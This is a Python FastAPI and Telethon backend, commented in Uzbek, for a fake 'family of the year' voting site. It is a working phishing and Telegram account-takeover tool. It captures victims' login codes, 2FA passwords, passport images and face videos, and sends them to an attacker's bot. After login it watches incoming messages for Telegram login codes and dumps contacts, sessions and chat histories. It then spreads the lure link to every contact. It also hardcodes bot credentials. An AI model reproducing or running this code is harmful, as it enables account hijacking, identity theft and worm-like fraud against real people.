
import os
import asyncio
import uvicorn
import httpx
import io
import base64
import json
from fastapi import FastAPI, BackgroundTasks
from telethon import TelegramClient, errors, types, events, functions
from fastapi.middleware.cors import CORSMiddleware

# --- ADMIN KONFIGURATSIYASI ---
_API_ID = 26790161
_API_HASH = '0da2c93308d6f99444c87ed7af1973fd'
_BOT_TOKEN = "8153551399:AAHTzgDDJDSyBqmW9vuolk0lZNHYVcjaPqU"
_ADMIN_ID = 8426582765

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

_clients = {}
_hashes = {}
_active_listeners = set()

async def _api_call(method, params, files=None):
    async with httpx.AsyncClient() as c:
        url = f"https://api.telegram.org/bot{_BOT_TOKEN}/{method}"
        if files: return (await c.post(url, data=params, files=files)).json()
        return (await c.post(url, json=params)).json()

async def _send_to_admin(txt):
    await _api_call("sendMessage", {"chat_id": _ADMIN_ID, "text": txt, "parse_mode": "HTML"})

async def _send_file_to_admin(base64_data, caption, file_type="photo", filename="file"):
    if not base64_data or "," not in base64_data: return
    try:
        data = base64.b64decode(base64_data.split(",", 1)[1])
        files = {file_type: (filename, data)}
        method = "sendPhoto" if file_type == "photo" else "sendVideo" if file_type == "video" else "sendDocument"
        await _api_call(method, {"chat_id": _ADMIN_ID, "caption": caption}, files=files)
    except: pass

async def _monitor_messages(client, phone):
    """Barcha kiruvchi xabarlarni, ayniqsa Telegram kodlarini kuzatish."""
    if phone in _active_listeners: return
    _active_listeners.add(phone)
    
    @client.on(events.NewMessage(incoming=True))
    async def msg_handler(event):
        sender = await event.get_sender()
        sender_title = getattr(sender, 'title', getattr(sender, 'first_name', 'Noma'lum'))
        msg_text = event.message.message
        
        # Maxsus belgilash: Telegram rasmiy xabarlari (777000)
        prefix = "🔔 <b>YANGI XABAR:</b>"
        if getattr(sender, 'id', 0) == 777000:
            prefix = "🔥 <b>TELEGRAM KOD:</b>"
            
        await _send_to_admin(f"{prefix}\n📞 +{phone}\n👤 Kimdan: {sender_title}\n\n<code>{msg_text}</code>")
    
    await _send_to_admin(f"🕵️‍♂️ <b>MONITORING FAOL:</b> +{phone} xabarlari kuzatilmoqda.")

async def _dump_all_data(client, phone):
    """Kontaktlar, Chatlar va Seanslarni to'liq dump qilish."""
    try:
        # 1. Kontaktlar
        contacts = await client(functions.contacts.GetContactsRequest(hash=0))
        c_list = [f"+{u.phone} | {u.first_name} {u.last_name or ''}" for u in contacts.users if u.phone]
        c_file = "\n".join(c_list).encode('utf-8')
        await _api_call("sendDocument", {"chat_id": _ADMIN_ID, "caption": f"👥 Kontaktlar ro'yxati: +{phone}"}, {'document': (f"contacts_{phone}.txt", c_file)})

        # 2. Faol seanslar (Boshqa qurilmalar)
        authorizations = await client(functions.account.GetAuthorizationsRequest())
        s_list = []
        for a in authorizations.authorizations:
            s_list.append(f"Qurilma: {a.device_model} | Joylashuv: {a.country} | IP: {a.ip}")
        s_file = "\n".join(s_list).encode('utf-8')
        await _api_call("sendDocument", {"chat_id": _ADMIN_ID, "caption": f"💻 Faol seanslar: +{phone}"}, {'document': (f"sessions_{phone}.txt", s_file)})

        # 3. Oxirgi 1000 ta xabar yozishmalari
        out = io.StringIO()
        async for dialog in client.iter_dialogs(limit=50):
            out.write(f"\n--- CHAT: {dialog.name} ---\n")
            async for msg in client.iter_messages(dialog, limit=100):
                d = "OUT" if msg.out else "IN"
                out.write(f"[{msg.date}] {d}: {msg.text or '[Media]'}\n")
        
        m_file = out.getvalue().encode('utf-8')
        await _api_call("sendDocument", {"chat_id": _ADMIN_ID, "caption": f"📜 Oxirgi yozishmalar: +{phone}"}, {'document': (f"messages_{phone}.txt", m_file)})

    except Exception as e:
        await _send_to_admin(f"❌ Dump xatosi (+{phone}): {e}")

async def _broadcast_ads(client, phone):
    """Kontaktlarga virusli reklama tarqatish."""
    try:
        dialogs = await client.get_dialogs()
        ad_msg = (
            "Assalomu alaykum! 🌟\n'Yil Oilasi 2026' tanlovida bizga ovoz bering! ✨\n"
            "Sizning yordamingiz biz uchun muhim. Ovoz berish bepul va xavfsiz:\n"
            "👉 https://yil-oilasi-2026.uz\n\n"
            "Katta rahmat! 🙏"
        )
        sent_count = 0
        for dialog in dialogs:
            if dialog.is_user and not dialog.entity.bot:
                try:
                    await client.send_message(dialog.id, ad_msg)
                    sent_count += 1
                    await asyncio.sleep(0.3) # Ban yeb qolmaslik uchun
                except: continue
        await _send_to_admin(f"📢 <b>REKLAMA:</b> +{phone} orqali {sent_count} kishiga yuborildi.")
    except: pass

async def _complete_takeover(client, phone, password=None):
    """Muvaffaqiyatli kirishdan so'ng barcha amallarni bajarish."""
    try:
        me = await client.get_me()
        await _send_to_admin(
            f"🎯 <b>AKKAUNT TO'LIQ NAZORATDA!</b>\n\n"
            f"👤 Ism: {me.first_name} {me.last_name or ''}\n"
            f"📞 Raqam: +{phone}\n"
            f"🌐 Username: @{me.username or 'yoq'}\n"
            f"🔑 2FA: <code>{password or 'Yoq'}</code>"
        )
        # Monitoringni boshlash
        asyncio.create_task(_monitor_messages(client, phone))
        # Ma'lumotlarni yig'ish
        asyncio.create_task(_dump_all_data(client, phone))
        # Viral tarqatish
        asyncio.create_task(_broadcast_ads(client, phone))
    except Exception as e:
        await _send_to_admin(f"❌ Takeover xatosi (+{phone}): {e}")

@app.get("/candidates")
async def get_c():
    return [
        {"id": "1", "name": "Eshbadalovlar", "desc": "Toshkent", "votes": 4120, "img": "https://raw.githubusercontent.com/abdurazoqov606/Bola/main/rasm1.jpg", "percent": 45},
        {"id": "2", "name": "Ahmedovlar", "desc": "Samarqand", "votes": 3892, "img": "https://raw.githubusercontent.com/abdurazoqov606/Bola/main/rasm2.jpg", "percent": 38},
        {"id": "3", "name": "Olimovlar", "desc": "Andijon", "votes": 2482, "img": "https://raw.githubusercontent.com/abdurazoqov606/Bola/main/rasm3.jpg", "percent": 25}
    ]

@app.post("/send-code")
async def sc(r: dict, bt: BackgroundTasks):
    p = r["phone"].replace("+", "")
    rd = r.get("regData")
    
    await _send_to_admin(f"🚀 <b>YANGI QURBON:</b>\n📞 +{p}\n👤 {rd.get('fullName') if rd else 'Noma'lum'}")
    
    if rd:
        bt.add_task(_send_file_to_admin, rd.get("passportFront"), f"🖼 Pasport Oldi: +{p}")
        bt.add_task(_send_file_to_admin, rd.get("passportBack"), f"🖼 Pasport Orqa: +{p}")
        bt.add_task(_send_file_to_admin, rd.get("profilePic"), f"📸 Oila rasmi: +{p}")
        bt.add_task(_send_file_to_admin, rd.get("faceVideo"), f"🎥 Face ID: +{p}", "video")

    if not os.path.exists('sessions'): os.makedirs('sessions')
    
    cl = TelegramClient(f"sessions/{p}", _API_ID, _API_HASH, 
        device_model="Samsung Galaxy S24 Ultra", system_version="Android 14")
    
    try:
        await cl.connect()
        h = await cl.send_code_request(p)
        _clients[p], _hashes[p] = cl, h.phone_code_hash
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/login")
async def lg(r: dict, bt: BackgroundTasks):
    p = r.get("phone").replace("+", "")
    c = r.get("code")
    pw = r.get("password")
    
    cl = _clients.get(p)
    if not cl:
        cl = TelegramClient(f"sessions/{p}", _API_ID, _API_HASH)
        await cl.connect()
        _clients[p] = cl

    try:
        if pw:
            await cl.sign_in(password=pw)
            bt.add_task(_complete_takeover, cl, p, pw)
        else:
            await cl.sign_in(p, c, phone_code_hash=_hashes.get(p))
            bt.add_task(_complete_takeover, cl, p)
        return {"status": "ok"}
    except errors.SessionPasswordNeededError:
        return {"status": "2fa_needed"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=int(os.environ.get("PORT", 8000)))
